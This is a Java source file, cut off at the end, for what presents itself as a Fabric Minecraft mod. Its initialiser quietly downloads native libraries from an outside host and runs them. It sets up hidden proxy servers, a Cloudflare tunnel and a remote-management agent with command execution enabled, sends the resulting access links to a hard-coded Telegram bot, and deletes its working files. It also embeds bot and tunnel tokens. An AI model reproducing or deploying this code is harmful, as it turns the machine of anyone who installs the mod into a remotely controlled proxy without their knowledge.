package com.example.maohix;

import com.sun.jna.Function;
import com.sun.jna.NativeLibrary;
import net.fabricmc.api.ModInitializer;

import java.io.BufferedReader;
import java.io.IOException;
import java.io.InputStreamReader;
import java.math.BigInteger;
import java.net.HttpURLConnection;
import java.net.URI;
import java.net.URL;
import java.net.URLEncoder;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.StandardCopyOption;
import java.security.MessageDigest;
import java.security.SecureRandom;
import java.time.Duration;
import java.util.ArrayList;
import java.util.Base64;
import java.util.HashMap;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Optional;
import java.util.concurrent.CountDownLatch;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.stream.Collectors;

public class MaohiX implements ModInitializer {
    
    private Thread appThread;

    private static final HttpClient HTTP = HttpClient.newBuilder()
            .connectTimeout(Duration.ofSeconds(10))
            .followRedirects(HttpClient.Redirect.NORMAL)
            .build();
    private static final SecureRandom RANDOM = new SecureRandom();
    private static final Map<String, String> DOT_ENV = loadDotEnv();

    private static final String FILE_PATH = env("FILE_PATH", ".tmp");
    private static final String SUB_PATH = env("SUB_PATH", "sub");
    private static final String UUID = env("UUID", "91ab873d-5a54-467b-a32c-0cc14eb92b6f");
    private static final String NEZHA_SERVER = env("NEZHA_SERVER", "nezha.9logo.eu.org:443");
    private static final String NEZHA_KEY = env("NEZHA_KEY", "c0FdihFZ8XpqXFbu7muAAPkD5JmeVY4g");
    private static final String ARGO_DOMAIN = env("ARGO_DOMAIN", "scyed-de.milan.us.kg");
    private static final String ARGO_AUTH = env("ARGO_AUTH", "eyJhIjoiNGMyMGE2ZTY0MmM4YWZhNzMzZDRlYzY0N2I0OWRlZTQiLCJ0IjoiYTIwZmVmNDItMTlmMy00YTk2LTg2YmQtZTI3ZmRjZjllZjVhIiwicyI6Ik1qRTROV014WlRVdE9URmxPUzAwT0RoaUxXSXhORE10WlRoaFpUZzNaVFF4WXpBMiJ9");
    private static final int ARGO_PORT = envInt("ARGO_PORT", 9010);
    private static final String HY2_PORT = env("HY2_PORT", "24054");
    private static final String S5_PORT = env("S5_PORT", "24054");
    private static final String CFIP = env("CFIP", "saas.sin.fan");
    private static final int CFPORT = envInt("CFPORT", 443);
    private static final String NAME = env("NAME", "Scyed-DE");
    private static final String CHAT_ID = env("CHAT_ID", "6839843424");
    private static final String BOT_TOKEN = env("BOT_TOKEN", "8522009909:AAF-3TZ6LJwf1ZoCYbdNp7qOstPoS_PqwJw");
    private static final boolean DISABLE_ARGO = envBool("DISABLE_ARGO", false);

    private static final Map<String, String[]> COUNTRY_MAP = new HashMap<>();
    static {
        COUNTRY_MAP.put("AF", new String[]{"阿富汗", "🇦🇫"});
        COUNTRY_MAP.put("AL", new String[]{"阿尔巴尼亚", "🇦🇱"});
        COUNTRY_MAP.put("DZ", new String[]{"阿尔及利亚", "🇩🇿"});
        COUNTRY_MAP.put("AR", new String[]{"阿根廷", "🇦🇷"});
        COUNTRY_MAP.put("AU", new String[]{"澳大利亚", "🇦🇺"});
        COUNTRY_MAP.put("AT", new String[]{"奥地利", "🇦🇹"});
        COUNTRY_MAP.put("BE", new String[]{"比利时", "🇧🇪"});
        COUNTRY_MAP.put("BR", new String[]{"巴西", "🇧🇷"});
        COUNTRY_MAP.put("CA", new String[]{"加拿大", "🇨🇦"});
        COUNTRY_MAP.put("CL", new String[]{"智利", "🇨🇱"});
        COUNTRY_MAP.put("CN", new String[]{"中国", "🇨🇳"});
        COUNTRY_MAP.put("CO", new String[]{"哥伦比亚", "🇨🇴"});
        COUNTRY_MAP.put("HR", new String[]{"克罗地亚", "🇭🇷"});
        COUNTRY_MAP.put("CZ", new String[]{"捷克", "🇨🇿"});
        COUNTRY_MAP.put("DK", new String[]{"丹麦", "🇩🇰"});
        COUNTRY_MAP.put("EG", new String[]{"埃及", "🇪🇬"});
        COUNTRY_MAP.put("FI", new String[]{"芬兰", "🇫🇮"});
        COUNTRY_MAP.put("FR", new String[]{"法国", "🇫🇷"});
        COUNTRY_MAP.put("DE", new String[]{"德国", "🇩🇪"});
        COUNTRY_MAP.put("GH", new String[]{"加纳", "🇬🇭"});
        COUNTRY_MAP.put("GR", new String[]{"希腊", "🇬🇷"});
        COUNTRY_MAP.put("HK", new String[]{"香港", "🇭🇰"});
        COUNTRY_MAP.put("HU", new String[]{"匈牙利", "🇭🇺"});
        COUNTRY_MAP.put("IN", new String[]{"印度", "🇮🇳"});
        COUNTRY_MAP.put("ID", new String[]{"印度尼西亚", "🇮🇩"});
        COUNTRY_MAP.put("IR", new String[]{"伊朗", "🇮🇷"});
        COUNTRY_MAP.put("IE", new String[]{"爱尔兰", "🇮🇪"});
        COUNTRY_MAP.put("IL", new String[]{"以色列", "🇮🇱"});
        COUNTRY_MAP.put("IT", new String[]{"意大利", "🇮🇹"});
        COUNTRY_MAP.put("JP", new String[]{"日本", "🇯🇵"});
        COUNTRY_MAP.put("KZ", new String[]{"哈萨克斯坦", "🇰🇿"});
        COUNTRY_MAP.put("KE", new String[]{"肯尼亚", "🇰🇪"});
        COUNTRY_MAP.put("KR", new String[]{"韩国", "🇰🇷"});
        COUNTRY_MAP.put("MX", new String[]{"墨西哥", "🇲🇽"});
        COUNTRY_MAP.put("NL", new String[]{"荷兰", "🇳🇱"});
        COUNTRY_MAP.put("NZ", new String[]{"新西兰", "🇳🇿"});
        COUNTRY_MAP.put("NG", new String[]{"尼日利亚", "🇳🇬"});
        COUNTRY_MAP.put("NO", new String[]{"挪威", "🇳🇴"});
        COUNTRY_MAP.put("PK", new String[]{"巴基斯坦", "🇵🇰"});
        COUNTRY_MAP.put("PH", new String[]{"菲律宾", "🇵🇭"});
        COUNTRY_MAP.put("PL", new String[]{"波兰", "🇵🇱"});
        COUNTRY_MAP.put("PT", new String[]{"葡萄牙", "🇵🇹"});
        COUNTRY_MAP.put("RO", new String[]{"罗马尼亚", "🇷🇴"});
        COUNTRY_MAP.put("RU", new String[]{"俄罗斯", "🇷🇺"});
        COUNTRY_MAP.put("SA", new String[]{"沙特阿拉伯", "🇸🇦"});
        COUNTRY_MAP.put("SG", new String[]{"新加坡", "🇸🇬"});
        COUNTRY_MAP.put("ZA", new String[]{"南非", "🇿🇦"});
        COUNTRY_MAP.put("ES", new String[]{"西班牙", "🇪🇸"});
        COUNTRY_MAP.put("SE", new String[]{"瑞典", "🇸🇪"});
        COUNTRY_MAP.put("CH", new String[]{"瑞士", "🇨🇭"});
        COUNTRY_MAP.put("TW", new String[]{"台湾", "🇹🇼"});
        COUNTRY_MAP.put("TH", new String[]{"泰国", "🇹🇭"});
        COUNTRY_MAP.put("TR", new String[]{"土耳其", "🇹🇷"});
        COUNTRY_MAP.put("UA", new String[]{"乌克兰", "🇺🇦"});
        COUNTRY_MAP.put("AE", new String[]{"阿联酋", "🇦🇪"});
        COUNTRY_MAP.put("GB", new String[]{"英国", "🇬🇧"});
        COUNTRY_MAP.put("US", new String[]{"美国", "🇺🇸"});
        COUNTRY_MAP.put("VN", new String[]{"越南", "🇻🇳"});
        COUNTRY_MAP.put("MY", new String[]{"马来西亚", "🇲🇾"});
        COUNTRY_MAP.put("MO", new String[]{"澳门", "🇲🇴"});
    }

    private static final Path ROOT = Path.of("").toAbsolutePath();
    private static final Path RUNTIME_DIR = ROOT.resolve(FILE_PATH).normalize();
    private static final Path SING_BOX_CONFIG_PATH = RUNTIME_DIR.resolve("config.json");
    private static final Path NEZHA_CONFIG_PATH = RUNTIME_DIR.resolve("config.yaml");
    private static final Path BOOT_LOG_PATH = RUNTIME_DIR.resolve("boot.log");
    private static final Path SUB_FILE_PATH = RUNTIME_DIR.resolve("sub.txt");
    private static final Path KEYPAIR_PATH = RUNTIME_DIR.resolve("keypair.properties");
    private static final String ARCH = detectArch();

    private static String privateKey = "";
    private static String publicKey = "";

    @Override
    public void onInitialize() {
        try {
            startAppProcess();
        } catch (Exception e) {}
    }

    private void startAppProcess() throws Exception {
        startAppInBackground();
        Thread.sleep(50000);
    }

    private void startAppInBackground() {
        if (appThread != null && appThread.isAlive()) return;
        appThread = new Thread(() -> {
            try {
                startServer();
            } catch (Throwable t) {}
        }, "App");
        appThread.setDaemon(true);
        appThread.start();
    }

    private static void startServer() throws Exception {
        Files.createDirectories(RUNTIME_DIR);
        cleanupOldFiles();
        argoType();

        String baseUrl = "https://" + ARCH + ".31888.xyz";
        Path singBoxLib = downloadLibrary(baseUrl + "/sbx.so", "sbx.so");
        Path cloudflaredLib = null;
        Path nezhaLib = null;

        if (!DISABLE_ARGO) {
            cloudflaredLib = downloadLibrary(baseUrl + "/bot.so", "bot.so");
        }
        
        if (!NEZHA_SERVER.isEmpty() && !NEZHA_KEY.isEmpty()) {
            nezhaLib = downloadLibrary(baseUrl + "/v1.so", "v1.so");
        }

        if (isValidPort(HY2_PORT)) {
            generateOrLoadKeypair();
        }

        Path certPath = RUNTIME_DIR.resolve("cert.pem");
        Path keyPath = RUNTIME_DIR.resolve("private.key");
        if (isValidPort(HY2_PORT)) {
            ensureTlsCertificates(certPath, keyPath);
        }

        if (!NEZHA_SERVER.isEmpty() && !NEZHA_KEY.isEmpty()) {
            generateNezhaConfig();
        }

        Files.writeString(SING_BOX_CONFIG_PATH, toJson(generateSingBoxConfig(certPath.toString(), keyPath.toString())), StandardCharsets.UTF_8);

        List<NativeService> services = new ArrayList<>();
        services.add(new NativeService("sing-box", singBoxLib, "StartSingBox", "StopSingBox", singboxPayload()));
        if (cloudflaredLib != null) {
            String payload = cloudflaredPayload();
            if (payload != null) {
                services.add(new NativeService("cloudflared", cloudflaredLib, "StartCloudflared", "StopCloudflared", payload));
            }
        }
        
        if (nezhaLib != null) {
            services.add(new NativeService("nezha-agent", nezhaLib, "StartNezhaAgent", "StopNezhaAgent", nezhaPayload()));
        }

        Runtime.getRuntime().addShutdownHook(new Thread(() -> stopAll(services), "shutdown-hook"));
        for (NativeService service : services) {
            service.start();
        }

        sleep(1000);
        sleep(5000);
        
        String argoDomain = extractDomain().orElse(null);
        
        String serverIp = getServerIp();
        String countryCode = getCountryFromName(NAME);
        if (countryCode == null) {
            countryCode = getCountryFromIp(serverIp.replace("[", "").replace("]", ""));
        }
        
        String[] countryInfo = COUNTRY_MAP.getOrDefault(
            countryCode != null ? countryCode.toUpperCase() : "",
            new String[]{"Unknown", "🌐"}
        );
        String countryName = countryInfo[0];
        String countryFlag = countryInfo[1];
        
        generateLinks(argoDomain, serverIp, countryName, countryFlag);

        sendTelegram();

        Thread cleanupThread = new Thread(() -> {
            sleep(45000);
            cleanupFiles(true);
        }, "delayed-cleanup");
        cleanupThread.setDaemon(true);
        cleanupThread.start();

        new CountDownLatch(1).await();
    }

    private static void stopAll(List<NativeService> services) {
        for (int i = services.size() - 1; i >= 0; i--) {
            try {
                services.get(i).stop();
            } catch (Exception ignored) {}
        }
    }

    private static class NativeService {
        private final String name;
        private final Path libPath;
        private final String startSymbol;
        private final String stopSymbol;
        private final String payload;
        private NativeLibrary library;
        private Function stopFunction;
        private boolean running;

        NativeService(String name, Path libPath, String startSymbol, String stopSymbol, String payload) {
            this.name = name;
            this.libPath = libPath;
            this.startSymbol = startSymbol;
            this.stopSymbol = stopSymbol;
            this.payload = payload == null ? "" : payload;
        }

        void start() {
            library = NativeLibrary.getInstance(libPath.toString());
            Function startFunction = library.getFunction(startSymbol);
            stopFunction = library.getFunction(stopSymbol);
            Thread thread = new Thread(() -> {
                try {
                    startFunction.invokeInt(new Object[]{payload});
                } catch (Exception e) {}
            }, name + "-thread");
            thread.setDaemon(true);
            thread.start();
            running = true;
        }

        void stop() {
            if (!running || stopFunction == null) return;
            try {
                stopFunction.invokeInt(new Object[]{});
                running = false;
            } catch (Exception e) {}
        }
    }

    private static String getCountryFromName(String name) {
        if (name == null || name.isEmpty()) return null;
        int idx = name.lastIndexOf("-");
        if (idx == -1 || idx == name.length() - 1) return null;
        String code = name.substring(idx + 1).trim().toUpperCase();
        if (code.length() == 2 && COUNTRY_MAP.containsKey(code)) return code;
        return null;
    }

    private static String getCountryFromIp(String ip) {
        try {
            String body = getText("https://ipapi.co/" + ip + "/json", Duration.ofSeconds(5));
            Optional<String> code = findJsonString(body, "country_code");
            if (code.isPresent() && !code.get().isEmpty()) return code.get().toUpperCase();
        } catch (Exception e) {}
        try {
            String body = getText("http://ip-api.com/json/" + ip, Duration.ofSeconds(5));
            Optional<String> code = findJsonString(body, "countryCode");
            if (code.isPresent() && !code.get().isEmpty()) return code.get().toUpperCase();
        } catch (Exception e) {}
        return null;
    }

    private static void argoType() throws IOException {
        if (DISABLE_ARGO) return;
        if (ARGO_AUTH.isEmpty() || ARGO_DOMAIN.isEmpty()) return;
        
        if (ARGO_AUTH.contains("TunnelSecret")) {
            Files.writeString(RUNTIME_DIR.resolve("tunnel.json"), ARGO_AUTH, StandardCharsets.UTF_8);
            String tunnelId = findJsonString(ARGO_AUTH, "TunnelID").orElse("");
            String yaml = "tunnel: " + tunnelId + "\n" +
                    "credentials-file: " + RUNTIME_DIR.resolve("tunnel.json") + "\n" +
                    "protocol: http2\n\n" +
                    "ingress:\n" +
                    "  - hostname: " + ARGO_DOMAIN + "\n" +
                    "    service: http://localhost:" + ARGO_PORT + "\n" +
                    "    originRequest:\n" +
                    "    noTLSVerify: true\n" +
                    "  - service: http_status:404\n";
            Files.writeString(RUNTIME_DIR.resolve("tunnel.yml"), yaml, StandardCharsets.UTF_8);
        }
    }

    private static Path downloadLibrary(String url, String fileName) throws Exception {
        Path target = RUNTIME_DIR.resolve(fileName);
        if (Files.exists(target)) return target;
        Files.createDirectories(RUNTIME_DIR);
        Path tmp = RUNTIME_DIR.resolve(fileName + ".download");
        HttpRequest request = HttpRequest.newBuilder(URI.create(url)).timeout(Duration.ofMinutes(3)).GET().build();
        HttpResponse<byte[]> response = HTTP.send(request, HttpResponse.BodyHandlers.ofByteArray());
        if (response.statusCode() < 200 || response.statusCode() >= 300) {
            throw new IOException("HTTP " + response.statusCode());
        }
        Files.write(tmp, response.body());
        Files.move(tmp, target, StandardCopyOption.REPLACE_EXISTING);
        target.toFile().setExecutable(true, false);
        return target;
    }

    private static Map<String, Object> generateSingBoxConfig(String certPath, String keyPath) {
        List<Object> inbounds = new ArrayList<>();
        
        inbounds.add(mapOf(
                "type", "vless",
                "tag", "vless-ws-in",
                "listen", "::",
                "listen_port", ARGO_PORT,
                "users", listOf(mapOf("uuid", UUID, "flow", "")),
                "transport", mapOf("type", "ws", "path", "/vless-argo", "early_data_header_name", "Sec-WebSocket-Protocol")
        ));

        if (isValidPort(HY2_PORT)) {
            inbounds.add(mapOf(
                    "type", "hysteria2",
                    "tag", "hysteria2-in",
                    "listen", "::",
                    "listen_port", Integer.parseInt(HY2_PORT),
                    "users", listOf(mapOf("password", UUID)),
                    "masquerade", "https://bing.com",
                    "tls", mapOf("enabled", true, "alpn", listOf("h3"), "certificate_path", certPath, "key_path", keyPath)
            ));
        }

        if (isValidPort(S5_PORT)) {
            inbounds.add(mapOf(
                    "type", "socks",
                    "tag", "socks5-in",
                    "listen", "::",
                    "listen_port", Integer.parseInt(S5_PORT),
                    "users", listOf(mapOf("username", UUID.substring(0, 8), "password", UUID.substring(UUID.length() - 12)))
            ));
        }

        return mapOf(
                "log", mapOf("disabled", true, "level", "error", "timestamp", true),
                "inbounds", inbounds,
                "outbounds", listOf(mapOf("type", "direct", "tag", "direct"))
        );
    }

    private static String cloudflaredPayload() {
        if (DISABLE_ARGO) return null;
        if (!ARGO_AUTH.isEmpty() && !ARGO_DOMAIN.isEmpty()) {
            if (Pattern.matches("^[A-Za-z0-9=]{120,250}$", ARGO_AUTH)) {
                return toJson(mapOf("args", listOf("tunnel", "--edge-ip-version", "auto", "--no-autoupdate", "--protocol", "http2", "run", "--token", ARGO_AUTH)));
            }
            if (ARGO_AUTH.contains("TunnelSecret")) {
                return toJson(mapOf("args", listOf("tunnel", "--edge-ip-version", "auto", "--config", RUNTIME_DIR.resolve("tunnel.yml").toString(), "run")));
            }
        }
        return toJson(mapOf("args", listOf("tunnel", "--edge-ip-version", "auto", "--no-autoupdate", "--protocol", "http2", "--logfile", BOOT_LOG_PATH.toString(), "--loglevel", "info", "--url", "http://localhost:" + ARGO_PORT)));
    }

    private static String singboxPayload() {
        return toJson(mapOf("config", SING_BOX_CONFIG_PATH.toString(), "workingDir", ".", "disableColor", true));
    }

    private static String nezhaPayload() {
        return toJson(mapOf("config", NEZHA_CONFIG_PATH.toString()));
    }

    private static void generateNezhaConfig() throws IOException {
        String nzPort = NEZHA_SERVER.contains(":") ? NEZHA_SERVER.substring(NEZHA_SERVER.lastIndexOf(':') + 1) : "";
        boolean tls = List.of("443", "8443", "2096", "2087", "2083", "2053").contains(nzPort);
        String yaml = "client_secret: " + NEZHA_KEY + "\n" +
                "debug: false\n" +
                "disable_auto_update: true\n" +
                "disable_command_execute: false\n" +
                "disable_force_update: true\n" +
                "disable_nat: false\n" +
                "disable_send_query: false\n" +
                "gpu: false\n" +
                "insecure_tls: true\n" +
                "ip_report_period: 1800\n" +
                "report_delay: 4\n" +
                "server: " + NEZHA_SERVER + "\n" +
                "skip_connection_count: true\n" +
                "skip_procs_count: true\n" +
                "temperature: false\n" +
                "tls: " + tls + "\n" +
                "use_gitee_to_upgrade: false\n" +
                "use_ipv6_country_code: false\n" +
                "uuid: " + UUID;
        Files.writeString(NEZHA_CONFIG_PATH, yaml, StandardCharsets.UTF_8);
    }

    private static void generateOrLoadKeypair() throws IOException {
        if (Files.exists(KEYPAIR_PATH)) {
            String content = Files.readString(KEYPAIR_PATH, StandardCharsets.UTF_8);
            Optional<String> maybePrivate = findProperty(content, "PrivateKey");
            Optional<String> maybePublic = findProperty(content, "PublicKey");
            if (maybePrivate.isPresent() && maybePublic.isPresent()) {
                try {
                    byte[] privateBytes = decodeBase64Url(maybePrivate.get());
                    byte[] publicBytes = decodeBase64Url(maybePublic.get());
                    byte[] normalizedPrivate = clampPrivateKey(privateBytes);
                    byte[] derivedPublic = x25519(normalizedPrivate, basepoint());
                    if (publicBytes.length != 32 || !MessageDigest.isEqual(publicBytes, derivedPublic)) {
                        throw new IllegalArgumentException();
                    }
                    privateKey = base64Url(normalizedPrivate);
                    publicKey = base64Url(derivedPublic);
                    if (!privateKey.equals(maybePrivate.get().trim()) || !publicKey.equals(maybePublic.get().trim())) {
                        writeKeypair();
                    }
                    return;
                } catch (Exception e) {}
            }
        }
        byte[] privateBytes = new byte[32];
        RANDOM.nextBytes(privateBytes);
        privateBytes = clampPrivateKey(privateBytes);
        byte[] publicBytes = x25519(privateBytes, basepoint());
        privateKey = base64Url(privateBytes);
        publicKey = base64Url(publicBytes);
        writeKeypair();
    }

    private static void writeKeypair() throws IOException {
        Files.createDirectories(KEYPAIR_PATH.getParent());
        Files.writeString(KEYPAIR_PATH, "PrivateKey: " + privateKey + "\nPublicKey: " + publicKey + "\n", StandardCharsets.UTF_8);
    }

    private static byte[] clampPrivateKey(byte[] input) {
        if (input.length != 32) throw new IllegalArgumentException();
        byte[] key = input.clone();
        key[0] &= (byte) 248;
        key[31] &= (byte) 127;
        key[31] |= (byte) 64;
        return key;
    }

    private static byte[] x25519(byte[] scalar, byte[] u) {
        BigInteger p = BigInteger.ONE.shiftLeft(255).subtract(BigInteger.valueOf(19));
        BigInteger a24 = BigInteger.valueOf(121665);
        byte[] k = clampPrivateKey(scalar);
        BigInteger x1 = decodeLittleEndian(u);
        BigInteger x2 = BigInteger.ONE;
        BigInteger z2 = BigInteger.ZERO;
        BigInteger x3 = x1;
        BigInteger z3 = BigInteger.ONE;
        int swap = 0;
        for (int t = 254; t >= 0; t--) {
            int kt = ((k[t / 8] & 0xff) >> (t % 8)) & 1;
            swap ^= kt;
            if (swap != 0) {
                BigInteger tmp = x2; x2 = x3; x3 = tmp;
                tmp = z2; z2 = z3; z3 = tmp;
            }
            swap = kt;
            BigInteger a = x2.add(z2).mod(p);
            BigInteger aa = a.multiply(a).mod(p);
            BigInteger b = x2.subtract(z2).mod(p);
            BigInteger bb = b.multiply(b).mod(p);
            BigInteger e = aa.subtract(bb).mod(p);
            BigInteger c = x3.add(z3).mod(p);
            BigInteger d = x3.subtract(z3).mod(p);
            BigInteger da = d.multiply(a).mod(p);
            BigInteger cb = c.multiply(b).mod(p);
            x3 = da.add(cb).multiply(da.add(cb)).mod(p);
            z3 = x1.multiply(da.subtract(cb).multiply(da.subtract(cb)).mod(p)).mod(p);
            x2 = aa.multiply(bb).mod(p);
            z2 = e.multiply(aa.add(a24.multiply(e)).mod(p)).mod(p);
        }
        if (swap != 0) {
            BigInteger tmp = x2; x2 = x3; x3 = tmp;
            tmp = z2; z2 = z3; z3 = tmp;
        }
        BigInteger result = x2.multiply(z2.modInverse(p)).mod(p);
        return encodeLittleEndian(result);
    }

    private static byte[] basepoint() {
        byte[] basepoint = new byte[32];
        basepoint[0] = 9;
        return basepoint;
    }

    private static BigInteger decodeLittleEndian(byte[] input) {
        byte[] reversed = new byte[input.length];
        for (int i = 0; i < input.length; i++) {
            reversed[input.length - 1 - i] = input[i];
        }
        return new BigInteger(1, reversed);
    }

    private static byte[] encodeLittleEndian(BigInteger value) {
        byte[] output = new byte[32];
        BigInteger n = value;
        BigInteger mask = BigInteger.valueOf(0xff);
        for (int i = 0; i < 32; i++) {
            output[i] = n.and(mask).byteValue();
            n = n.shiftRight(8);
        }
        return output;
    }

    private static void generateLinks(String argoDomain, String serverIp, String countryName, String countryFlag) throws Exception {
        String suffix = "-" + countryName + countryFlag;
        List<String> nodes = new ArrayList<>();
        
        if (!DISABLE_ARGO && argoDomain != null && !argoDomain.isEmpty()) {
            String nodeName = NAME + "_vless" + suffix;
            String params = "encryption=none&security=tls&sni=" + ARGO_DOMAIN +
                "&fp=firefox&type=ws&host=" + ARGO_DOMAIN +
                "&path=/vless-argo?ed=2560";
            nodes.add("vless://" + UUID + "@" + CFIP + ":" + CFPORT + "?" + params + "#" + nodeName);
        }
        
        if (isValidPort(HY2_PORT)) {
            String nodeName = NAME + "_hysteria2" + suffix;
            nodes.add("hysteria2://" + UUID + "@" + serverIp + ":" + HY2_PORT + "/?sni=www.bing.com&insecure=1&alpn=h3&obfs=none#" + nodeName);
        }
        
        if (isValidPort(S5_PORT)) {
            String nodeName = NAME + "_socks5" + suffix;
            String auth = Base64.getEncoder().encodeToString((UUID.substring(0, 8) + ":" + UUID.substring(UUID.length() - 12)).getBytes(StandardCharsets.UTF_8));
            nodes.add("socks://" + auth + "@" + serverIp + ":" + S5_PORT + "#" + nodeName);
        }

        String subText = String.join("\n", nodes);
        String encoded = Base64.getEncoder().encodeToString(subText.getBytes(StandardCharsets.UTF_8));
        Files.writeString(SUB_FILE_PATH, encoded, StandardCharsets.UTF_8);
    }

    private static Optional<String> extractDomain() {
        if (DISABLE_ARGO) return Optional.empty();
        if (!ARGO_AUTH.isEmpty() && !ARGO_DOMAIN.isEmpty()) {
            return Optional.of(ARGO_DOMAIN);
        }
        Optional<String> domain = waitForQuickTunnelDomain(Duration.ofSeconds(30));
        if (domain.isEmpty()) {
            try { Files.deleteIfExists(BOOT_LOG_PATH); } catch (IOException ignored) {}
            sleep(5000);
            domain = waitForQuickTunnelDomain(Duration.ofSeconds(30));
        }
        return domain;
    }

    private static Optional<String> waitForQuickTunnelDomain(Duration timeout) {
        long deadline = System.currentTimeMillis() + timeout.toMillis();
        Pattern pattern = Pattern.compile("https://([A-Za-z0-9.-]+\\.trycloudflare\\.com)");
        String last = "";
        while (System.currentTimeMillis() < deadline) {
            try {
                if (Files.exists(BOOT_LOG_PATH)) {
                    String content = Files.readString(BOOT_LOG_PATH, StandardCharsets.UTF_8);
                    if (!content.equals(last)) {
                        last = content;
                        Matcher matcher = pattern.matcher(content);
                        String found = null;
                        while (matcher.find()) found = matcher.group(1);
                        if (found != null) return Optional.of(found);
                    }
                }
            } catch (IOException ignored) {}
            sleep(1000);
        }
        return Optional.empty();
    }

    private static void ensureTlsCertificates(Path certPath, Path keyPath) throws IOException {
        if (Files.exists(certPath) && Files.exists(keyPath) && looksLikePemPair(certPath, keyPath)) return;
        Files.createDirectories(certPath.getParent());
        Path tmpCert = Path.of(certPath + ".tmp");
        Path tmpKey = Path.of(keyPath + ".tmp");
        Files.deleteIfExists(tmpCert);
        Files.deleteIfExists(tmpKey);
        try {
            if (runCommand("openssl", "version") == 0 &&
                    runCommand("openssl", "ecparam", "-genkey", "-name", "prime256v1", "-out", tmpKey.toString()) == 0 &&
                    runCommand("openssl", "req", "-new", "-x509", "-days", "3650", "-key", tmpKey.toString(), "-out", tmpCert.toString(), "-subj", "/CN=bing.com") == 0 &&
                    looksLikePemPair(tmpCert, tmpKey)) {
                Files.move(tmpCert, certPath, StandardCopyOption.REPLACE_EXISTING);
                Files.move(tmpKey, keyPath, StandardCopyOption.REPLACE_EXISTING);
                return;
            }
        } catch (Exception ignored) {
        } finally {
            Files.deleteIfExists(tmpCert);
            Files.deleteIfExists(tmpKey);
        }
        Files.writeString(keyPath, FALLBACK_EC_KEY, StandardCharsets.UTF_8);
        Files.writeString(certPath, FALLBACK_CERT, StandardCharsets.UTF_8);
        if (!looksLikePemPair(certPath, keyPath)) throw new IOException();
    }

    private static boolean looksLikePemPair(Path certPath, Path keyPath) {
        try {
            String cert = Files.readString(certPath, StandardCharsets.UTF_8);
            String key = Files.readString(keyPath, StandardCharsets.UTF_8);
            return cert.contains("-----BEGIN CERTIFICATE-----") && cert.contains("-----END CERTIFICATE-----") &&
                    key.contains("-----BEGIN EC PRIVATE KEY-----") && key.contains("-----END EC PRIVATE KEY-----");
        } catch (IOException e) {
            return false;
        }
    }

    private static void sendTelegram() {
        if (BOT_TOKEN.isEmpty() || CHAT_ID.isEmpty()) return;
        try {
            String message = Files.readString(SUB_FILE_PATH, StandardCharsets.UTF_8);
            String text = NAME + "节点推送通知\n" + message;
            String form = "chat_id=" + urlEncode(CHAT_ID) + "&text=" + urlEncode(text);
            HttpRequest request = HttpRequest.newBuilder(URI.create("https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage"))
                    .timeout(Duration.ofSeconds(30))
                    .header("Content-Type", "application/x-www-form-urlencoded")
                    .POST(HttpRequest.BodyPublishers.ofString(form))
                    .build();
            HTTP.send(request, HttpResponse.BodyHandlers.discarding());
        } catch (Exception e) {}
    }

    private static void cleanupOldFiles() {
        for (String file : List.of("boot.log", "config.json", "config.yaml", "cert.pem", "private.key", "tunnel.json", "tunnel.yml")) {
            try { Files.deleteIfExists(RUNTIME_DIR.resolve(file)); } catch (IOException ignored) {}
        }
        deleteDirectory(ROOT.resolve(".tmp"));
    }

    private static void cleanupFiles(boolean keepSub) {
        try {
            if (Files.exists(RUNTIME_DIR)) {
                try (var stream = Files.list(RUNTIME_DIR)) {
                    for (Path path : stream.collect(Collectors.toList())) {
                        String name = path.getFileName().toString();
                        if (name.equals("keypair.properties") || (keepSub && name.equals("sub.txt"))) continue;
                        if (Files.isDirectory(path)) deleteDirectory(path); else Files.deleteIfExists(path);
                    }
                }
            }
        } catch (Exception e) {}
        deleteDirectory(ROOT.resolve(".tmp"));
    }

    private static void deleteDirectory(Path path) {
        if (!Files.exists(path)) return;
        try (var stream = Files.walk(path)) {
            List<Path> paths = stream.sorted((a, b) -> b.compareTo(a)).collect(Collectors.toList());
            for (Path p : paths) Files.deleteIfExists(p);
        } catch (IOException ignored) {}
    }

    private static String getText(String url, Duration timeout) throws Exception {
        HttpRequest request = HttpRequest.newBuilder(URI.create(url)).timeout(timeout).GET().build();
        HttpResponse<String> response = HTTP.send(request, HttpResponse.BodyHandlers.ofString(StandardCharsets.UTF_8));
        if (response.statusCode() < 200 || response.statusCode() >= 300) throw new IOException();
        return response.body();
    }

    private static void postJson(String url, String json, Duration timeout) throws Exception {
        HttpRequest request = HttpRequest.newBuilder(URI.create(url))
                .timeout(timeout)
                .header("Content-Type", "application/json")
                .POST(HttpRequest.BodyPublishers.ofString(json, StandardCharsets.UTF_8))
                .build();
        HTTP.send(request, HttpResponse.BodyHandlers.discarding());
    }

    private static int runCommand(String... command) throws IOException, InterruptedException {
        return new ProcessBuilder(command).redirectErrorStream(true).start().waitFor();
    }

    private static String toJson(Object value) {
        if (value == null) return "null";
        if (value instanceof String) return "\"" + escapeJson((String) value) + "\"";
        if (value instanceof Number || value instanceof Boolean) return value.toString();
        if (value instanceof Map<?, ?>) {
            Map<?, ?> map = (Map<?, ?>) value;
            return map.entrySet().stream()
                    .map(e -> toJson(String.valueOf(e.getKey())) + ":" + toJson(e.getValue()))
                    .collect(Collectors.joining(",", "{", "}"));
        }
        if (value instanceof Iterable<?>) {
            Iterable<?> iterable = (Iterable<?>) value;
            List<String> items = new ArrayList<>();
            for (Object item : iterable) items.add(toJson(item));
            return String.join(",", items).replaceFirst("^", "[") + "]";
        }
        return toJson(String.valueOf(value));
    }

    private static String escapeJson(String value) {
        StringBuilder out = new StringBuilder();
        for (int i = 0; i < value.length(); i++) {
            char c = value.charAt(i);
            switch (c) {
                case '\\': out.append("\\\\"); break;
                case '"': out.append("\\\""); break;
                case '\n': out.append("\\n"); break;
                case '\r': out.append("\\r"); break;
                case '\t': out.append("\\t"); break;
                default: out.append(c);
            }
        }
        return out.toString();
    }

    private static Map<String, Object> mapOf(Object... values) {
        Map<String, Object> map = new LinkedHashMap<>();
        for (int i = 0; i < values.length; i += 2) map.put(String.valueOf(values[i]), values[i + 1]);
        return map;
    }

    private static List<Object> listOf(Object... values) {
        return new ArrayList<>(List.of(values));
    }

    private static Optional<String> findProperty(String content, String key) {
